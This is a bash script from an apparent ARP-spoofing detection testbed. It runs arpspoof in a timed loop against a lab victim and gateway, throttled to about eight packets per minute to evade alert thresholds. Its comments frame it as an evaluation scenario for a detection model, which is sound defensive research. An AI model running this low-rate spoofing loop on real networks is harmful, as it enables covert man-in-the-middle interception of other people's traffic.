#!/bin/bash
# S10 — Low-and-slow ARP spoofing (adversarial density test)
# Run on VM-Attacker (Kali Linux)
#
# PURPOSE: Tests whether the model detects an attacker who deliberately
# sends ARP spoofs at ~8 packets/min to stay below typical alert thresholds.
# Uses the REAL attacker MAC (00:0C:29:A6:71:5E) — same OUI as all other
# VMs in the testbed. This isolates the rate/density effect only.
#
# Why real OUI: S10 tests a single adversarial dimension — low packet rate only.
# S4 handles the fake-OUI dimension separately (Scapy + Dell 00:14:22).
# Combining both in one scenario would conflate two independent effects.
# F6=1 for all S10 windows (real OUI, same as S1–S3, S5–S9).
#
# Behavioral features under low-and-slow:
#   - F1 (reply/request ratio)  : still elevated, but fewer samples → noisier
#   - F2 (unsolicited rate)     : still > 0
#   - F8 (pairing rate)         : still near 0 (no paired requests)
#   - F3, F9                    : small values, may not trigger threshold
#
# If model detects S10 → behavioral features are robust even at low rate.
# If model fails S10  → honest density-limit finding to report in §V-D.
#
# Rate: ~8 packets/min = 1 packet every 7.5s
# Window behavior: 30s window gets ~4 packets (just above MIN_PKTS=3)
#
# Usage: bash vm_attacker_s10_lowslow.sh [duration_seconds]
# Default: 1800s (30 min) — long run because low rate needs time to accumulate

DURATION="${1:-1800}"
VICTIM_IP="192.168.3.100"
GATEWAY_IP="192.168.3.1"
IFACE="eth0"
INTERVAL=7  # seconds between packets → ~8.5 pkt/min

echo "S10 — Low-and-slow ARP spoofing (real OUI, rate-limited)"
echo "  MAC     : real attacker MAC (00:0C:29:A6:71:5E via eth0)"
echo "  Rate    : ~8 packets/min (interval=${INTERVAL}s)"
echo "  Duration: ${DURATION}s"
echo "  Victim  : ${VICTIM_IP}  Gateway: ${GATEWAY_IP}"
echo "  Goal    : test detection at low packet density"
echo ""

END_TIME=$(( $(date +%s) + DURATION ))
COUNT=0

while [ "$(date +%s)" -lt "$END_TIME" ]; do
    # Send one unsolicited ARP reply (real NIC MAC used automatically)
    sudo arpspoof -i "$IFACE" -t "$VICTIM_IP" "$GATEWAY_IP" &
    SPOOF_PID=$!
    sleep 1
    kill "$SPOOF_PID" 2>/dev/null
    wait "$SPOOF_PID" 2>/dev/null

    COUNT=$(( COUNT + 1 ))
    if [ $(( COUNT % 10 )) -eq 0 ]; then
        ELAPSED=$(( $(date +%s) - (END_TIME - DURATION) ))
        echo "  ${ELAPSED}s — ${COUNT} bursts sent"
    fi

    sleep $(( INTERVAL - 1 ))
done

echo ""
echo "S10 done. Total bursts: ${COUNT} (~$(( COUNT * 2 )) packets)"
